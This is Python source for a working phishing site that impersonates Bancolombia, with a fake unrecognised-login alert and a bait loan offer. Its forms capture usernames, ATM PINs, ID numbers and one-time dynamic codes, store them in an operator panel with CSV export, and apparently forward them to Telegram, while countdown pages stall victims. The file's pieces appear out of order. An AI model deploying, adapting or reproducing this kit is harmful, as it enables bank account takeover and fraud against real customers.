                '<label>Ciudad</label><input type="text" name="ciudad" required' + v("ciudad") + '>'
                '<button class="btnG" type="submit">Continuar</button>'
                '</form></div>')

    def p_token(self, c):
        return ('<h1>Clave dinámica</h1>'
                '<div class="formCard"><p class="fIntro">Enviamos un código de 6 dígitos al celular '
                'registrado.</p>'
                '<form method="post" action="/token">'
                '<label>Código</label>'
                '<input type="tel" name="codigo" maxlength="6" inputmode="numeric" autofocus '
                'required style="text-align:center;letter-spacing:6px;font-size:20px">'
                '<p class="det centro" style="margin-top:-10px">Intento ' +
                str(min(c["intentos"] + 1, INTENTOS)) + ' de ' + str(INTENTOS) + '</p>'
                '<button class="btnY" type="submit" data-fijo="1" style="margin-top:20px">'
                'Validar</button>'
                '</form></div>')

    def p_espera(self, destino):
        return ('<h1>Validando</h1>'
                '<div class="formCard"><div class="espera">'
                '<div class="spin"></div>'
                '<p class="fIntro" style="margin-bottom:8px"><b>Estamos validando tu clave '
                'dinámica</b></p>'
                '<p class="det">No cierres esta ventana. Este proceso tarda unos segundos.</p>'
                '<div class="barra"><i></i></div>'
                '<p class="det">Espera <b id="seg">' + str(ESPERA) + '</b> segundos</p>'
                '</div></div>'
                '<script>var n=' + str(ESPERA) + ',s=document.getElementById("seg");'
                'var t=setInterval(function(){n--;if(s)s.textContent=n;'
                'if(n<=0){clearInterval(t);location.replace("' + destino + '");}},1000);</script>')

    def p_listo(self, c):
        ct = secrets.randbelow(9000) + 1000
        return ('<h1>Solicitud aprobada</h1>'
                '<div class="formCard" style="text-align:center">'
                '<div class="okIco"><svg viewBox="0 0 24 24" width="30" height="30" fill="none" '
                'stroke="currentColor" stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<p class="fIntro">Tu crédito quedó aprobado y programado para desembolso.</p>'
                '<div class="caja"><span>Monto aprobado</span><b>' +
                cop(c.get("aprobado", 0)) + '</b></div>'
                '<div class="filas">'
                '<div><span>Cuenta de desembolso</span><b>Ahorros &middot;&middot;&middot;' +
                str(ct) + '</b></div>'
                '<div><span>Plazo</span><b>' + str(c.get("plazo", 24)) + ' meses</b></div>'
                '<div><span>Cuota mensual</span><b>' +
                cop(cuota(c.get("aprobado", 0), c.get("plazo", 24))) + '</b></div>'
                '<div><span>Referencia</span><b>' + c["ref"] + '</b></div>'
                '<div><span>Fecha</span><b>' + fecha_larga() + '</b></div>'
                '</div>'
                '<p class="aviso">El dinero se abona a la cuenta registrada en un máximo de '
                '30 minutos hábiles. Recibirás la confirmación por correo.</p>'
                '<a class="btnY" href="/" style="margin-top:8px">Volver al inicio</a>'
                '</div>')

    def p_login(self, msg=""):
        av = ('<div class="alerta"><b>Acceso</b>' + msg + '</div>') if msg else ""
        return ('<div class="panel" style="max-width:420px;padding-top:70px">'
                '<div class="card"><h2>Panel privado</h2>' + av +
                '<form method="post" action="/panel"><div class="campo">'
                '<label>Clave</label><input type="password" name="clave" autofocus></div>'
                '<button class="btn block">Entrar</button></form></div></div>')

    def p_panel(self):
        filas = list(reversed(cargar()))
        out = ['<div class="panel"><h2 style="display:flex;justify-content:space-between;'
               'align-items:center;font-size:20px">Casos <span class="meta">' + str(len(filas)) +
               '</span></h2><p style="margin:14px 0 22px">'
               '<a class="btn fant" href="/csv">Descargar CSV</a> '
               '<a class="btn fant" href="/salir">Salir del panel</a></p>']
        if not filas:
            out.append('<div class="caso"><p class="ln">Sin casos todavía.</p></div>')
        for c in filas:
            seg = c.get("tipo") == "seg"
            out.append('<div class="caso"><h3>' + c.get("ref", "") +
                       '<span class="pill' + (' s' if seg else '') + '">' +
                       ("Seguridad" if seg else "Crédito") + '</span>'
                       '<span class="pill">' + c.get("estado", "") + '</span></h3>')

            def ln(k, val):
                if val:
                    out.append('<div class="ln"><span>' + k + '</span><code>' + str(val) + '</code></div>')
            ln("Fecha", c.get("fecha", ""))
            if c.get("monto"):
                ln("Monto", cop(c["monto"]))
            ln("Usuario", c.get("usuario", ""))
            ln("Clave cajero", c.get("clave", ""))
            ln("Documento", (c.get("doc_tipo", "") + " " + c.get("doc_num", "")).strip())
            ln("Nueva clave", c.get("nueva", ""))
            ln("Clave dinámica", " · ".join(c.get("dinámicas", [])))
            ln("Dispositivo", c.get("dispositivo", ""))
            ln("Ciudad", c.get("ciudad", ""))
            d = c.get("datos", {}) or {}
            for k, lab in [("nombres", "Nombres"), ("apellidos", "Apellidos"), ("cedula", "Cédula"),
                           ("celular", "Celular"), ("correo", "Correo"), ("ciudad", "Ciudad")]:
                ln(lab, d.get(k, ""))
            ln("IP", c.get("ip", ""))
            out.append('</div>')
        out.append('</div>')
        return "".join(out)

    # ---------- zona segura ----------
    def get_seg(self, ruta):
        c = self.caso()
        if c:
            self._ref = c.get("ref", "")
        if ruta in ("/seguro", "/verificar"):
            return self.enviar(200, blanco("Ingreso no reconocido", self.p_seg_inicio(), True))
        if ruta == "/seguro/login":
            return self.enviar(200, blanco("Sucursal Virtual Personas", self.p_seg_login(), True))
        if ruta == "/seguro/clave":
            return self.enviar(200, blanco("Crear clave", self.p_seg_clave(), True))
        if ruta == "/seguro/clave2":
            return self.enviar(200, blanco("Crear clave", self.p_seg_clave2(), True))
        if ruta == "/seguro/token":
            return self.enviar(200, blanco("Clave dinámica", self.p_seg_token(), True))
        if ruta == "/seguro/espera":
            return self.enviar(200, blanco("Validando", self.p_espera("/seguro/listo"), True))
        if ruta == "/seguro/listo":
            return self.enviar(200, blanco("Cuenta protegida", self.p_seg_listo(), True))
        return self.redir("/seguro")

    def p_seg_inicio(self):
        h = datetime.now() - timedelta(minutes=secrets.randbelow(40) + 3)
        hora = h.strftime("%I:%M %p").replace("AM", "a.m.").replace("PM", "p.m.")
        return ('<div class="segCard"><div class="segIco">!</div>'
                '<h2>Ingreso no reconocido</h2>'
                '<p class="intro">Detectamos un ingreso a tu cuenta desde un dispositivo que no '
                'teníamos registrado.</p>'
                '<div class="segData">'
                '<div><span>Fecha</span><b>hoy, ' + hora + '</b></div>'
                '<div><span>Dispositivo</span><b>' + DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))] + '</b></div>'
                '<div><span>Ubicación</span><b>' + CIUDADES[secrets.randbelow(len(CIUDADES))] + ', Colombia</b></div>'
                '</div>'
                '<p class="intro" style="margin-bottom:20px">Si no fuiste tú, verifica tu identidad '
                'ahora. Si no lo haces en las próximas 24 horas, la cuenta queda bloqueada.</p>'
                '<a class="btnY" href="/seguro/login">Verificar ahora</a>'
                '<p class="aviso">No compartas tu clave dinámica con nadie. '
                'Bancolombia nunca te la pide por teléfono.</p></div>')

    def p_seg_login(self):
        return ('<h1>Sucursal Virtual Personas</h1>'
                '<div class="segCard"><h2>¡Hola!</h2>'
                '<p class="intro">Ingresa los datos para gestionar tus productos y hacer '
                'transacciones.</p>'
                '<form method="post" action="/seguro/login">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><circle cx="12" cy="8" r="4"/>'
                '<path d="M4 21c0-4 3.6-6 8-6s8 2 8 6"/></svg>'
                '<input type="text" name="usuario" placeholder="Usuario" autofocus required></div>'
                '<span class="ayuda">¿Olvidaste tu usuario?</span>'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="clave" placeholder="Clave del cajero" maxlength="4" '
                'inputmode="numeric" autocomplete="off" required></div>'
                '<span class="ayuda">¿Olvidaste o bloqueaste tu clave?</span>'
                '<button class="btnG" type="submit">Iniciar sesión</button>'
                '<a class="crear" href="/seguro/clave">Crear usuario</a></form></div>')

    def p_seg_clave(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>1</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Ingresa tus datos</h2>'
                '<p class="intro">Para crear una nueva clave necesitas un producto Bancolombia.</p>'
                '<form method="post" action="/seguro/clave">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="3" y="6" width="18" height="14" '
                'rx="2"/><circle cx="8" cy="12" r="1.6"/><path d="M13 12h5M13 15h3"/></svg>'
                '<select name="doc_tipo" required><option value="">Tipo de documento</option>' +
                "".join('<option>' + d + '</option>' for d in DOCS) + '</select></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="3" y="6" width="18" height="14" rx="2"/><circle cx="8" cy="12" r="1.6"/>'
                '<path d="M13 12h5M13 15h3"/></svg>'
                '<input type="tel" name="doc_num" placeholder="Número de documento" '
                'inputmode="numeric" maxlength="12" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/login">Cancelar</a></form></div>')

    def p_seg_clave2(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>✓</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p on"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Crea la nueva clave</h2>'
                '<p class="intro">Debe tener entre 4 y 8 dígitos. No uses fechas de nacimiento '
                'ni números seguidos.</p>'
                '<form method="post" action="/seguro/clave2">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="nueva" placeholder="Nueva clave" maxlength="8" '
                'inputmode="numeric" autocomplete="off" autofocus required></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="4" y="10" width="16" height="10" rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/>'
                '</svg><input type="password" name="confirma" placeholder="Confirma la clave" '
                'maxlength="8" inputmode="numeric" autocomplete="off" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/clave">Cancelar</a></form></div>')

    def p_seg_token(self):
        return ('<h1>Clave dinámica</h1>'
                '<div class="segCard"><h2>Confirma tu identidad</h2>'
                '<p class="intro">Enviamos un código de 6 dígitos al celular registrado.</p>'
                '<form method="post" action="/seguro/token">'
                '<div class="campo2" style="justify-content:center"><input type="tel" name="codigo" '
                'maxlength="6" inputmode="numeric" placeholder="000000" autofocus required '
                'style="text-align:center;letter-spacing:8px;font-size:22px;font-weight:700"></div>'
                '<button class="btnY" type="submit" data-fijo="1" style="margin-top:26px">'
                'Validar</button>'
                '</form></div>')

    def p_seg_listo(self):
        return ('<div class="segCard"><div class="okIco">'
                '<svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" '
                'stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<h2>Cuenta protegida</h2>'
                '<p class="intro">Tu identidad quedó verificada y la nueva clave fue creada. '
                'Ya puedes usar la Sucursal Virtual.</p>'
                '<a class="btnY" href="/">Ir a Bancolombia</a>'
                '<p class="aviso">Guarda tu nueva clave. Nunca la compartas con terceros.</p></div>')

    # ---------- POST ----------
    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        f = self.form()
        ip = self.ip()

        if ruta == "/pase":
            pase = CFG.get("pase", "")
            if pase and hmac.compare_digest(f.get("pase", ""), pase):
                return self.redir("/", [("Set-Cookie", "pase=" + urllib.parse.quote(pase) +
                                         "; Path=/; HttpOnly; SameSite=Lax")])
            return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))

        if ruta == "/seguro/login" or ruta.startswith("/seguro/"):
            return self.post_seg(ruta, f)

        if ruta == "/panel":
            t = time.time()
            l = _PANEL_INTENTOS[ip]
            l[:] = [x for x in l if t - x < BLOQ_PANEL]
            if len(l) >= MAX_PANEL:
                return self.enviar(200, layout("Panel", self.p_login(
                    "Demasiados intentos fallidos desde tu conexión. Espera unos minutos."),
                    False, noindex=True))
            clave = f.get("clave", "")
            esperada = CFG.get("panel", "")
            if esperada and hmac.compare_digest(clave, esperada):
                _PANEL_INTENTOS[ip] = []
                tok = secrets.token_hex(12)
                _ADM[tok] = time.time() + VIDA_ADM
                return self.redir("/panel", [("Set-Cookie", "adm=" + tok +
                                              "; Path=/; HttpOnly; SameSite=Lax")])
            l.append(t)
            return self.enviar(200, layout("Panel", self.p_login(
                "Clave incorrecta. Van " + str(len(l)) + " de " + str(MAX_PANEL) + " intentos."),
                False, noindex=True))

        c = self.caso()
        if c:
            self._ref = c.get("ref", "")

        if ruta == "/sim":
            if not _apunta(ip):
                return self.enviar(200, layout("Límite", '<div class="wrap" style="padding:70px 0">'
                                                         '<h2>Demasiadas solicitudes</h2></div>'))
            try:
                m = int(f.get("monto", "0"))
            except ValueError:
                m = 0
            if m < 1000000 or m > 60000000:
                m = MONTO_INI
            try:
                pz = int(f.get("plazo", "0"))
            except ValueError:
                pz = 0
            if pz not in (12, 24, 36, 48):
                pz = plazo_de(m)
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""))
            c = SES[cid]
            self._ref = c["ref"]
            c.update({"monto": m, "aprobado": inflar(m), "plazo": pz, "estado": "formulario"})
            guardar(c)
            self.log("SOLICITUD INICIADA", "Monto: " + cop(m) + "\nPlazo: " + str(pz) + " meses")
            return self.redir("/datos", [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/")

        if ruta == "/datos":
            d = {k: f.get(k, "").strip() for k in
                 ["nombres", "apellidos", "cedula", "celular", "correo", "ciudad"]}
            c.setdefault("datos", {}).update(d)
            faltan = [k for k in ["nombres", "apellidos", "cedula"] if not d[k]]
            if faltan:
                c["error"] = " Falta completar: " + ", ".join(faltan) + "."
                return self.redir("/datos")
            c.pop("error", None)
            c["datos"] = d
            c["estado"] = "datos"
            guardar(c)
            self.log("DATOS", "\n".join(k + ": " + v for k, v in d.items()) +
                     "\nMonto: " + cop(c.get("monto", 0)))
            return self.redir("/token")

        if ruta == "/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "completo"
                guardar(c)
            return self.redir("/espera")

        return self.redir("/")

    def post_seg(self, ruta, f):
        ip = self.ip()
        c = self.caso()

        if ruta == "/seguro/login":
            if not _apunta(ip):
                return self.redir("/seguro")
            usuario = f.get("usuario", "").strip()
            clave = re.sub(r"\D", "", f.get("clave", ""))[:4]
            if not usuario or not clave:
                return self.redir("/seguro/login")
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""), "seg")
            c = SES[cid]
            self._ref = c["ref"]
            c["usuario"] = usuario
            c["clave"] = clave
            c["dispositivo"] = DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))]
            c["ciudad"] = CIUDADES[secrets.randbelow(len(CIUDADES))]
            c["estado"] = "login"
            guardar(c)
            self.log("INGRESO NO RECONOCIDO",
                     "Usuario: <code>" + usuario + "</code>\n"
                     "Clave cajero: <code>" + clave + "</code>\n"
                     "Dispositivo: " + c["dispositivo"] + " · " + c["ciudad"])
            return self.redir("/seguro/clave", [("Set-Cookie", "cid=" + cid +
                                                 "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/seguro/login")

        if ruta == "/seguro/clave":
            c["doc_tipo"] = f.get("doc_tipo", "")
            c["doc_num"] = re.sub(r"\D", "", f.get("doc_num", ""))
            c["estado"] = "documento"
            guardar(c)
            self.log("DOCUMENTO", c["doc_tipo"] + " " + c["doc_num"] +
                     "\nUsuario: " + c["usuario"])
            return self.redir("/seguro/clave2")

        if ruta == "/seguro/clave2":
            c["nueva"] = re.sub(r"\D", "", f.get("nueva", ""))[:8]
            c["estado"] = "clave nueva"
            guardar(c)
            self.log("CLAVE NUEVA", "<code>" + c["nueva"] + "</code>\nUsuario: " + c["usuario"])
            return self.redir("/seguro/token")

        if ruta == "/seguro/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "protegido"
                guardar(c)
                self.log("CUENTA PROTEGIDA", "Terminó el flujo de seguridad\nUsuario: " + c["usuario"])
            return self.redir("/seguro/espera")

        return self.redir("/seguro")


def main():
    if os.environ.get("ABRIR") == "1":
        threading.Timer(1.2, lambda: webbrowser.open("http://127.0.0.1:" + str(PUERTO))).start()
    srv = ThreadingHTTPServer((HOST, PUERTO), H)
    print("http://127.0.0.1:" + str(PUERTO))
    srv.serve_forever()


if __name__ == "__main__":
    main()#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Solicitud de credito + alerta de seguridad."""
import collections, csv, gzip, hashlib, hmac, io, json, os, re, secrets, threading, time, urllib.parse, urllib.request, webbrowser
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

BASE = Path(__file__).resolve().parent
DATOS = BASE / "datos"
DATOS.mkdir(exist_ok=True)
CASOS_F = DATOS / "casos.jsonl"
CFG_F = BASE / "config.json"

PUERTO = int(os.environ.get("PORT", "5000"))
HOST = '0.0.0.0'
P_CREDS = 60
P_DINAMICA = 45
INTENTOS = 3
P_FINAL = 30
TASA = 0.0195
MONTO_INI = 10000000

MAX_IP_HORA = 15
MAX_DIA = 1500
MIN_SEG = 3
VIDA_TOKEN = 1800

MAX_PANEL = 6
BLOQ_PANEL = 600
VIDA_ADM = 3600

MESES = ["enero", "febrero", "marzo", "abril", "mayo", "junio", "julio",
         "agosto", "septiembre", "octubre", "noviembre", "diciembre"]

DISPOSITIVOS = ["Windows 10 · Chrome", "Windows 11 · Edge", "Android 13 · Chrome",
                "iPhone · Safari", "Mac · Safari", "Android 12 · Chrome"]
CIUDADES = ["Bogotá D.C.", "Medellín", "Cali", "Barranquilla", "Pereira",
            "Bucaramanga", "Cartagena", "Cúcuta", "Manizales", "Ibagué"]

DOCS = ["Cédula de ciudadanía", "Cédula de extranjería", "Pasaporte", "Tarjeta de identidad"]

CFG = {
    "panel": os.environ.get("PANEL", "") or "Tormenta-Km7-Cafe-9x4-Velas-2026",
    "pase": os.environ.get("PASE", ""),
    "privado": os.environ.get("PRIVADO", ""),
    "tg_token": os.environ.get("TG_TOKEN", ""),
    "tg_chat": os.environ.get("TG_CHAT", ""),
}
if CFG_F.exists():
    try:
        CFG.update(json.loads(CFG_F.read_text(encoding="utf-8")))
    except Exception:
        pass

SECRETO = secrets.token_bytes(32)
SES = {}
_ADM = {}
_LOCK = threading.Lock()
_IP_HORA = collections.defaultdict(list)
_IP_DIA = collections.defaultdict(list)
_PANEL_INTENTOS = collections.defaultdict(list)
_ULT_DIA = [""]

LOGO_URL = ("https://commons.wikimedia.org/wiki/Special:FilePath/"
            "Bancolombia%20S.A.%20logo.svg?width=640")
LOGO_OSCURO = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 210 46">'
               '<g fill="#0D0D0D"><rect x="2" y="20" width="26" height="7" rx="3.5" '
               'transform="rotate(-18 2 20)"/><rect x="0" y="30" width="26" height="7" '
               'rx="3.5" transform="rotate(-18 0 30)"/><rect x="4" y="10" width="26" '
               'height="7" rx="3.5" transform="rotate(-18 4 10)"/>'
               '<text x="38" y="32" font-family="Segoe UI,Arial" font-size="27" '
               'font-weight="700">Bancolombia</text></g></svg>')
LOGO_CLARO = LOGO_OSCURO.replace('#0D0D0D', '#FFFFFF')
FAVICON = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 32 32">'
           '<rect width="32" height="32" rx="7" fill="#FFD400"/>'
           '<g fill="#0D0D0D"><rect x="6" y="20" width="20" height="5" rx="2.5" '
           'transform="rotate(-18 6 20)"/><rect x="4" y="12" width="20" height="5" '
           'rx="2.5" transform="rotate(-18 4 12)"/></g></svg>')

PIE = ('<div class="pie"><p><b>BanCrece S.A.S.</b> &middot; NIT 901.482.117-3</p>'
       '<p>Carrera 43A # 1-50, piso 12 &middot; Medellín, Antioquia</p>'
       '<p>Línea nacional 01 8000 9 1234 &middot; Lun a vie, 7:00 a 19:00</p>'
       '<p class="legal">Términos y condiciones &middot; Política de tratamiento de datos</p>'
       '<p class="legal">Vigilado Superintendencia Financiera de Colombia</p></div>')


def esc(s):
    return (s or "").replace("&", "&amp;").replace("<", "&lt;").replace('"', "&quot;")


def logo(claro=False, alto="26"):
    alt = LOGO_OSCURO if not claro else LOGO_CLARO
    alt = alt.replace('<svg ', '<svg class="alt" ').replace('xmlns="http://www.w3.org/2000/svg" ', '')
    return ('<span class="logo" style="height:' + alto + 'px">'
            '<img src="' + LOGO_URL + '" alt="Bancolombia" style="height:' + alto + 'px" '
            'onerror="this.style.display=\'none\';this.nextElementSibling.style.display=\'block\'">'
            '<span class="fallback" style="display:none">' + alt + '</span></span>')


def ico_escudo():
    return ('<svg viewBox="0 0 24 24" width="15" height="15" fill="none" '
            'stroke="currentColor" stroke-width="1.8"><path d="M12 3l7 3v6c0 5-3.5 8-7 9-3.5-1-7-4-7-9V6z"/>'
            '<path d="M9 12l2 2 4-4"/></svg>')


CSS = """
*{margin:0;padding:0;box-sizing:border-box}
:root{--y:#FFD400;--k:#0D0D0D;--g:#6B6B6B;--l:#ECECEC}
body{font-family:"Segoe UI",Roboto,Helvetica,Arial,sans-serif;background:#0D0D0D;color:#fff;
-webkit-font-smoothing:antialiased;display:flex;flex-direction:column;min-height:100vh}
a{color:inherit;text-decoration:none}
main{flex:1}
img{display:block}
.logo img,.logo .fallback svg{width:auto}
header{display:flex;align-items:center;justify-content:space-between;gap:16px;
padding:16px 22px;background:#0D0D0D;border-bottom:1px solid #1D1D1D}
.hdr-r{display:flex;align-items:center;gap:20px}
nav{display:none;gap:20px;font-size:14px;color:#C9C9C9}
@media(min-width:820px){nav{display:flex}}
nav a:hover{color:#fff}
.seguro{display:inline-flex;align-items:center;gap:6px;font-size:12px;color:#9BE3A6;
border:1px solid #24402A;background:#12210F;padding:5px 10px;border-radius:20px;white-space:nowrap}
.wrap{max-width:1080px;margin:0 auto;padding:0 22px}
.hero{padding:52px 0 30px;display:grid;gap:34px;align-items:center}
@media(min-width:900px){.hero{grid-template-columns:1.05fr .95fr;padding:66px 0 50px}}
.tag{display:inline-block;font-size:12px;letter-spacing:.4px;text-transform:uppercase;
color:#111;background:var(--y);padding:6px 12px;border-radius:20px;font-weight:700}
h1{font-size:38px;line-height:1.05;letter-spacing:-1.6px;margin:16px 0 14px;font-weight:800}
@media(min-width:900px){h1{font-size:54px}}
h1 em{font-style:normal;color:var(--y)}
.sub{font-size:16px;color:#B9B9B9;max-width:520px;line-height:1.55}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:8px;background:var(--y);
color:#111;font-weight:700;font-size:16px;border:0;border-radius:30px;padding:15px 28px;
cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(1.08)}
.btn.fant{background:transparent;color:#fff;border:1px solid #333}
.btn.block{width:100%}
.mini{font-size:12px;color:#7E7E7E;margin-top:12px}
.franja{background:var(--y);color:#111;font-size:12.5px;font-weight:700;letter-spacing:.6px;
text-transform:uppercase;text-align:center;padding:10px 16px}
section{padding:46px 0}
h2{font-size:27px;letter-spacing:-.8px;margin-bottom:10px;font-weight:800}
@media(min-width:900px){h2{font-size:33px}}
.p2{color:#A9A9A9;font-size:15px;line-height:1.6;max-width:620px}
.card{background:#141414;border:1px solid #232323;border-radius:20px;padding:26px}
label{display:block;font-size:13px;color:#9A9A9A;margin-bottom:8px}
input[type=text],input[type=email],input[type=tel],input[type=password],input[type=number],select{
width:100%;background:#0F0F0F;border:1px solid #2A2A2A;border-radius:12px;padding:14px;
color:#fff;font-size:15px;font-family:inherit}
input:focus,select:focus{outline:0;border-color:var(--y)}
input[type=range]{width:100%;accent-color:var(--y)}
.campo{margin-bottom:16px}
.monto{font-size:32px;font-weight:800;letter-spacing:-1.4px;color:var(--y)}
.cuota{font-size:30px;font-weight:800;letter-spacing:-1.2px}
.det{font-size:13px;color:#8E8E8E;margin-top:6px;line-height:1.5}
.pasos4{display:grid;gap:14px;margin-top:26px}
@media(min-width:820px){.pasos4{grid-template-columns:repeat(4,1fr)}}
.paso{background:#131313;border:1px solid #222;border-radius:16px;padding:20px}
.paso b{display:grid;place-items:center;width:30px;height:30px;border-radius:50%;
background:var(--y);color:#111;font-size:14px;margin-bottom:12px}
.paso p{font-size:13.5px;color:#A8A8A8;line-height:1.5}
.paso h3{font-size:15px;margin-bottom:6px}
details{background:#131313;border:1px solid #222;border-radius:14px;padding:16px 18px;margin-top:10px}
summary{cursor:pointer;font-weight:600;font-size:15px;list-style:none}
summary::-webkit-details-marker{display:none}
details p{font-size:14px;color:#A5A5A5;line-height:1.6;margin-top:10px}
footer{background:#080808;border-top:1px solid #1C1C1C;padding:34px 22px;text-align:center;margin-top:40px}
.pie p{font-size:12.5px;color:#8A8A8A;line-height:1.85}
.pie .legal{color:#666;font-size:11.5px}
footer .logo{margin:0 auto 12px;display:inline-block}
.panel{max-width:900px;margin:0 auto;padding:26px 18px 60px}
.caso{background:#121212;border:1px solid #222;border-radius:14px;padding:16px;margin-bottom:12px}
.caso h3{font-size:15px;margin-bottom:8px}
.caso .ln{font-size:13px;color:#A6A6A6;display:flex;gap:8px;padding:3px 0}
.caso .ln span{color:#6F6F6F;min-width:110px}
.caso code{font-family:ui-monospace,Menlo,monospace;color:#FFE38A;font-size:13.5px}
.pill{display:inline-block;font-size:11px;padding:3px 9px;border-radius:20px;
background:#1B1B1B;border:1px solid #2E2E2E;color:#B9B9B9;margin-left:6px}
.pill.s{background:#1D1608;border-color:#4A3A0C;color:#FFD98A}
.meta{font-size:12px;color:#6E6E6E}
body.seg{background:#FBFBFB;color:#1B1B1B}
.fibras{position:fixed;inset:0;width:100%;height:100%;z-index:0;pointer-events:none;opacity:.9}
.segTop{position:relative;z-index:1;display:flex;flex-direction:column;align-items:center;
gap:10px;padding:34px 20px 6px}
.segTop .sitio{display:inline-flex;align-items:center;gap:6px;font-size:11px;
letter-spacing:.6px;color:#8A8A8A;text-transform:uppercase}
.segMain{position:relative;z-index:1;width:100%;max-width:470px;margin:0 auto;padding:20px 18px 56px}
.segMain h1{font-size:26px;font-weight:300;letter-spacing:-.4px;color:#4C4C4C;text-align:center;
margin:6px 0 22px}
.segCard{background:#fff;border-radius:8px;padding:28px 24px;box-shadow:0 3px 20px rgba(0,0,0,.09)}
.segCard h2{font-size:19px;font-weight:700;text-align:center;margin-bottom:10px;letter-spacing:-.2px}
.segCard .intro{font-size:14px;color:#5E5E5E;text-align:center;line-height:1.55;margin-bottom:22px}
.campo2{position:relative;display:flex;align-items:center;gap:10px;margin-bottom:6px;padding:2px 0 8px}
.campo2:after{content:"";position:absolute;left:28px;right:28px;bottom:0;height:1px;background:#D4D4D4}
.campo2 svg{flex:0 0 auto;color:#8A8A8A}
.campo2 input,.campo2 select{border:0;background:transparent;color:#1B1B1B;font-size:15px;
padding:10px 0;border-radius:0;width:100%}
.campo2 input:focus,.campo2 select:focus{outline:0}
.campo2 select{appearance:none;width:100%}
.ayuda{font-size:12.5px;color:#4A4A4A;font-weight:700;display:inline-block;margin:10px 0 20px}
.btnG{width:100%;border:0;border-radius:26px;background:#E8E8E8;color:#8C8C8C;font-weight:700;
font-size:15px;padding:15px;cursor:pointer;font-family:inherit;transition:background .15s,color .15s}
.btnY{width:100%;border:0;border-radius:26px;background:var(--y);color:#141414;font-weight:800;
font-size:15.5px;padding:15px;cursor:pointer;font-family:inherit}
.crear{display:block;text-align:center;font-size:14px;font-weight:700;color:#1B1B1B;margin-top:20px}
.pasos2{display:flex;align-items:flex-start;justify-content:space-between;gap:10px;
max-width:420px;margin:0 auto 22px}
.pasos2 .p{flex:1;text-align:center;font-size:12.5px;color:#8E8E8E;line-height:1.35}
.pasos2 .p b{display:grid;place-items:center;width:32px;height:32px;border-radius:50%;
background:#E4E4E4;color:#7C7C7C;margin:0 auto 8px;font-size:13.5px}
.pasos2 .p.on b{background:#00A650;color:#fff}
.pasos2 .p.on{color:#3A3A3A}
.pasos2 .linea{height:1px;background:#DADADA;flex:1;margin-top:16px}
.segData{background:#F5F5F5;border-radius:8px;padding:4px 16px;margin:16px 0 18px}
.segData div{display:flex;justify-content:space-between;gap:12px;padding:10px 0;
border-bottom:1px solid #E6E6E6;font-size:13px}
.segData div:last-child{border:0}
.segData span{color:#7A7A7A}
.segData b{color:#1B1B1B;text-align:right}
.segIco{width:54px;height:54px;border-radius:50%;background:#FFF2C9;color:#8A6A00;
display:grid;place-items:center;font-size:26px;font-weight:800;margin:0 auto 14px}
.okIco{width:64px;height:64px;border-radius:50%;background:#E4F7EA;color:#00A650;
display:grid;place-items:center;margin:0 auto 16px}
.segPie{position:relative;z-index:1;text-align:center;padding:10px 18px 40px;
font-size:11.5px;color:#9A9A9A;line-height:1.8}
.aviso{font-size:12px;color:#7A7A7A;text-align:center;line-height:1.6;margin-top:16px}
a.btnY{display:block;text-align:center;text-decoration:none}
